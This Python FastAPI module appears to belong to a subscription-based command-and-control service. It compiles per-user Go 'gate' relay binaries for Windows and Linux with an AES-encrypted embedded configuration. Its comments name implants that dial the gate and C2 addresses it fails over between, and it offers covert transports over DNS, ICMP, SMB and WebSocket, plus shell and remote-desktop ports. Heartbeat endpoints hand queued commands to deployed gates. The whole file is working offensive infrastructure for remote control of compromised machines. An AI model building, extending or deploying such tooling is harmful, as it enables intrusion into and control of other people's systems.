import json
import os
import secrets
import shutil
import subprocess
import tempfile
from pathlib import Path

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding
from fastapi import APIRouter, HTTPException, Request
from fastapi.responses import FileResponse
from pydantic import BaseModel

from ..state import get_request_user_id, is_admin, get_server_domain, gate_tokens, gate_token_to_id
from ..codegen.constants import get_output_dir
from .. import database as db
from ..http_utils import request_json

router = APIRouter()

GATE_SRC_DIR = Path(__file__).parent.parent / "relay" / "gate"


def _relay_output_dir() -> Path:
    d = get_output_dir() / "_relays"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _encrypt_config(config_dict: dict) -> tuple[bytes, bytes, bytes]:
    key = secrets.token_bytes(32)
    iv = secrets.token_bytes(16)

    plaintext = json.dumps(config_dict).encode()

    padder = padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()

    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    enc = cipher.encryptor()
    ct = enc.update(padded) + enc.finalize()

    return ct, key, iv


def _build_relay(user_id: str, gate_config: dict,
                 target_os: str, target_arch: str) -> Path:
    ct, key, iv = _encrypt_config(gate_config)

    build_id = f"gate_{user_id[:8]}_{secrets.token_hex(4)}"
    out_dir = _relay_output_dir() / build_id
    out_dir.mkdir(parents=True, exist_ok=True)

    ext = ".exe" if target_os == "windows" else ""
    out_name = f"grevikt-gate{ext}"
    out_path = out_dir / out_name

    tmp_dir = tempfile.mkdtemp(prefix="gate_build_")
    try:
        for src_file in GATE_SRC_DIR.iterdir():
            if src_file.suffix == ".go" and src_file.name != "config.go":
                shutil.copy2(src_file, Path(tmp_dir) / src_file.name)
        go_mod = (
            "module gate\n\ngo 1.18\n\n"
            "require golang.org/x/crypto v0.17.0\n\n"
            "require (\n"
            "\tgolang.org/x/net v0.19.0 // indirect\n"
            "\tgolang.org/x/text v0.14.0 // indirect\n"
            ")\n"
        )
        (Path(tmp_dir) / "go.mod").write_text(go_mod)

        config_go = (
            f'package main\n\n'
            f'var (\n'
            f'\t_encHex = "{ct.hex()}"\n'
            f'\t_keyHex = "{key.hex()}"\n'
            f'\t_ivHex  = "{iv.hex()}"\n'
            f')\n'
        )
        (Path(tmp_dir) / "config.go").write_text(config_go)

        env = os.environ.copy()
        env["GOOS"] = target_os
        env["GOARCH"] = target_arch
        env["CGO_ENABLED"] = "0"

        tidy_env = os.environ.copy()
        tidy_env["CGO_ENABLED"] = "0"
        subprocess.run(
            ["go", "mod", "tidy"], capture_output=True, text=True,
            timeout=120, env=tidy_env, cwd=tmp_dir,
        )

        cmd = ["go", "build", "-o", str(out_path), "."]

        result = subprocess.run(
            cmd, capture_output=True, text=True, timeout=120,
            env=env, cwd=tmp_dir,
        )

        if result.returncode != 0:
            (out_dir / "build_error.log").write_text(
                f"Command: {' '.join(cmd)}\n\nSTDERR:\n{result.stderr}"
            )
            raise HTTPException(500, f"Gate build failed: {result.stderr[:200]}")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    (out_dir / "gate_meta.json").write_text(json.dumps({
        "transports": gate_config.get("transports", ["tcp", "http"]),
        "listen_port": gate_config.get("listen_port", 443),
        "gate_token": gate_config.get("gate_token", ""),
    }))

    return out_path


class RelayRequest(BaseModel):
    target_os: str = "linux"
    target_arch: str = "amd64"
    listen_port: int = 4443
    shell_port: int = 0
    desktop_port: int = 0
    upstream_host: str = "127.0.0.1"
    upstream_port: int = 0
    listen_host: str = ""   # address an implant dials to reach this gate
    upstream_hosts: list[str] = []  # ordered C2 addresses; the gate fails over
    http_port: int = 0
    transports: list[str] = ["tcp", "http"]
    dns_port: int = 0
    smb_port: int = 0
    ws_port: int = 0
    icmp_enabled: bool = False


VALID_GATE_TRANSPORTS = {"tcp", "http", "dns", "icmp", "smb", "ws"}


@router.post("/api/relay/generate")
async def generate_relay(req: RelayRequest, request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")

    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(401, "Not authenticated")

    admin = is_admin(request)
    if not admin:
        if not await db.is_license_active(user_id):
            raise HTTPException(403, "Active subscription required")

        perms = await db.get_user_permissions(user_id)
        if not perms.get("can_create_gates", True):
            raise HTTPException(403, "Gate creation is disabled for your account")

        allowed_gt = perms.get("allowed_gate_transports", [])
        if allowed_gt:
            bad = [t for t in req.transports if t not in allowed_gt]
            if bad:
                raise HTTPException(403, f"Transport(s) not allowed: {', '.join(bad)}")

        allowed_ports = perms.get("allowed_gate_ports", [])
        if allowed_ports and req.listen_port not in allowed_ports:
            raise HTTPException(403, f"Port {req.listen_port} not allowed")

    _sd = await get_server_domain()
    saas_host = req.upstream_host.strip() or _sd or request.headers.get("host", "").split(":")[0]
    if not saas_host:
        raise HTTPException(400, "SERVER_DOMAIN not configured and could not detect host")

    local_upstream = saas_host in ("127.0.0.1", "localhost", "0.0.0.0", "::1")
    upstream_tls = not local_upstream

    if req.target_os not in ("linux", "windows"):
        raise HTTPException(400, "target_os must be linux or windows")
    if req.target_arch not in ("amd64", "arm64", "386"):
        raise HTTPException(400, "target_arch must be amd64, arm64, or 386")

    transports = [t for t in req.transports if t in VALID_GATE_TRANSPORTS]
    if not transports:
        transports = ["tcp", "http"]

    gate_token = secrets.token_urlsafe(32)

    # Auto-derive upstream port: 443 for public domains (cloudflare/CDN/VPS), 8000 for local.
    # If the user explicitly passed the local SaaS port (8000) for an external TLS host, they
    # meant the cloudflare/CDN tunnel which is always on 443 externally — correct it silently.
    if req.upstream_port and not (upstream_tls and req.upstream_port == 8000):
        saas_port = str(req.upstream_port)
    elif upstream_tls:
        saas_port = "443"
    else:
        saas_port = "8000"

    # An explicit plaintext port means the operator is pointing the gate at a bare
    # HTTP listener (LAN IP, lab box, or the C2 started with --no-ssl). Assuming TLS
    # for every non-loopback host made the gate dial https://<lan-ip>:443 and fail
    # with "connection refused" while the C2 was happily serving plain HTTP.
    if req.upstream_port and req.upstream_port in (80, 8000, 8080, 8888):
        upstream_tls = False
        saas_port = str(req.upstream_port)

    http_port = req.http_port
    if not http_port and "http" in transports:
        http_port = 8443

    shell_port = req.shell_port if req.shell_port and "tcp" in transports else 0
    desktop_port = req.desktop_port if req.desktop_port and "tcp" in transports else 0

    # The gate only starts a listener when its port is set. A transport that is
    # switched on without a port would build but serve nothing, so give each one
    # a default port here.
    dns_port = req.dns_port or (5353 if "dns" in transports else 0)
    smb_port = req.smb_port or (4455 if "smb" in transports else 0)
    ws_port = req.ws_port or (8765 if "ws" in transports else 0)

    gate_config = {
        "saas_host": saas_host,
        "saas_hosts": [h for h in (req.upstream_hosts or []) if h.strip()] or None,
        "saas_port": saas_port,
        "listen_port": str(req.listen_port),
        "shell_port": str(shell_port) if shell_port else "",
        "desktop_port": str(desktop_port) if desktop_port else "",
        "upstream_tls": upstream_tls,
        "http_port": str(http_port) if http_port else "",
        "gate_token": gate_token,
        "transports": transports,
        "dns_port": str(dns_port) if "dns" in transports else "",
        "smb_port": str(smb_port) if "smb" in transports else "",
        "ws_port": str(ws_port) if "ws" in transports else "",
        "icmp_enabled": "icmp" in transports,
    }

    out_path = _build_relay(
        user_id=user_id,
        gate_config=gate_config,
        target_os=req.target_os,
        target_arch=req.target_arch,
    )

    build_id = out_path.parent.name
    gate_id = db.new_id()
    await db.create_gate(
        gate_id=gate_id,
        user_id=user_id,
        token=gate_token,
        name=build_id,
        transports_json=json.dumps(transports),
        listen_port=req.listen_port,
        host=(req.listen_host or "").strip().lower()[:253],
    )
    gate_tokens.add(gate_token)
    gate_token_to_id[gate_token] = gate_id

    same_machine = saas_host in ("127.0.0.1", "localhost", "0.0.0.0") or saas_host == (
        _sd or request.headers.get("host", "").split(":")[0]
    )
    warning = None
    saas_ports = {4444, 4445, 4446, 4455, 5353, 8000}
    if same_machine and req.listen_port == req.upstream_port:
        warning = (
            f"Gate listen port ({req.listen_port}) matches upstream port ({req.upstream_port}). "
            "If both run on the same machine, this will cause a port conflict."
        )
    gate_ports = {p for p in [req.listen_port, http_port] if p}
    conflicts = gate_ports & saas_ports
    if same_machine and conflicts:
        conflict_msg = (
            f"Gate port(s) {conflicts} conflict with SaaS listener ports. "
            "Change gate ports to avoid conflicts (SaaS uses 4444-4446, 4455, 5353, 8000)."
        )
        warning = f"{warning} {conflict_msg}" if warning else conflict_msg

    resp = {
        "status": "success",
        "build_id": build_id,
        "filename": out_path.name,
        "size": out_path.stat().st_size,
        "gate_token": gate_token,
        "transports": transports,
        "listen_port": req.listen_port,
        "http_port": http_port if http_port else None,
    }
    if warning:
        resp["warning"] = warning
    return resp


@router.get("/api/relay/download/{build_id}/{filename}")
async def download_relay(build_id: str, filename: str, request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")

    from ..routes.build import _is_downloadable
    if not _is_downloadable(filename):
        raise HTTPException(404, "Not found")
    _rod = _relay_output_dir()
    path = _rod / build_id / filename
    if not path.exists() or not path.is_file():
        raise HTTPException(404, "Not found")
    if not path.resolve().is_relative_to(_rod.resolve()):
        raise HTTPException(403, "Access denied")

    ip = request.client.host if request.client else ""
    ua = request.headers.get("user-agent", "")
    await db.record_download(user_id, build_id, filename, ip, ua)
    return FileResponse(path, filename=filename)


@router.get("/api/relay/list")
async def list_relays(request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")

    admin = is_admin(request)

    if admin:
        gates = await db.get_all_gates()
    else:
        gates = await db.get_gates_for_user(user_id)

    gate_map = {g["name"]: g for g in gates}

    relays = []
    _rod = _relay_output_dir()
    if not _rod.exists():
        return {"relays": relays}

    for d in sorted(_rod.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if not d.is_dir():
            continue
        if not admin and not d.name.startswith(f"gate_{user_id[:8]}_") and not d.name.startswith(f"relay_{user_id[:8]}_"):
            continue
        binaries = [f for f in d.iterdir() if f.is_file() and (f.name.startswith("grevikt-gate") or f.name.startswith("grevikt-relay"))]
        if not binaries:
            continue
        b = binaries[0]
        gate = gate_map.get(d.name)
        meta_file = d / "gate_meta.json"
        meta = {}
        if meta_file.exists():
            try:
                meta = json.loads(meta_file.read_text())
            except Exception:
                pass

        relays.append({
            "build_id": d.name,
            "filename": b.name,
            "size": b.stat().st_size,
            "created_at": int(d.stat().st_mtime),
            "transports": meta.get("transports") or (json.loads(gate["transports_json"]) if gate else ["tcp", "http"]),
            "gate_token": gate["token"][:8] + "…" if gate else None,
            "last_seen": gate["last_seen"] if gate else 0,
        })

    return {"relays": relays}


@router.delete("/api/relay/{build_id}")
async def delete_relay(build_id: str, request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")

    admin = is_admin(request)
    if not admin and not build_id.startswith(f"gate_{user_id[:8]}_") and not build_id.startswith(f"relay_{user_id[:8]}_"):
        raise HTTPException(404, "Not found")

    _rod = _relay_output_dir()
    path = _rod / build_id
    if not path.exists():
        raise HTTPException(404, "Not found")
    if not path.resolve().is_relative_to(_rod.resolve()):
        raise HTTPException(403, "Access denied")

    gates = await db.get_gates_for_user(user_id) if not admin else await db.get_all_gates()
    for g in gates:
        if g["name"] == build_id:
            gate_tokens.discard(g["token"])
            gate_token_to_id.pop(g["token"], None)
            await db.delete_gate(g["id"])
            break

    shutil.rmtree(path, ignore_errors=True)
    return {"ok": True}


_gate_heartbeats: dict[str, dict] = {}
_gate_alerts: list[dict] = []


@router.post("/api/gate/heartbeat")
async def gate_heartbeat(request: Request):
    token = request.headers.get("X-Gate-Token", "")
    if token not in gate_tokens:
        raise HTTPException(403, "Invalid gate token")
    try:
        body = await request_json(request)
    except Exception:
        return {"ok": True, "commands": []}
    gate_id = body.get("gate_id", token[:8])
    _gate_heartbeats[gate_id] = {
        **body,
        "last_seen": int(__import__("time").time()),
    }
    from ..state import gate_pending_cmds
    cmds = gate_pending_cmds.pop(gate_id, [])
    return {"ok": True, "commands": cmds}


@router.get("/api/gate/heartbeats")
async def list_heartbeats(request: Request):
    return _gate_heartbeats


@router.post("/api/gate/health/report")
async def gate_health_report(request: Request):
    token = request.headers.get("X-Gate-Token", "")
    if token not in gate_tokens:
        raise HTTPException(403, "Invalid gate token")
    body = await request_json(request)
    body["ts"] = int(__import__("time").time())
    _gate_alerts.append(body)
    if len(_gate_alerts) > 100:
        del _gate_alerts[:-100]
    return {"ok": True}


@router.get("/api/gate/alerts")
async def gate_alerts(request: Request):
    return _gate_alerts


@router.get("/api/gate/health")
async def gate_health_check(request: Request):
    return {"ok": True}
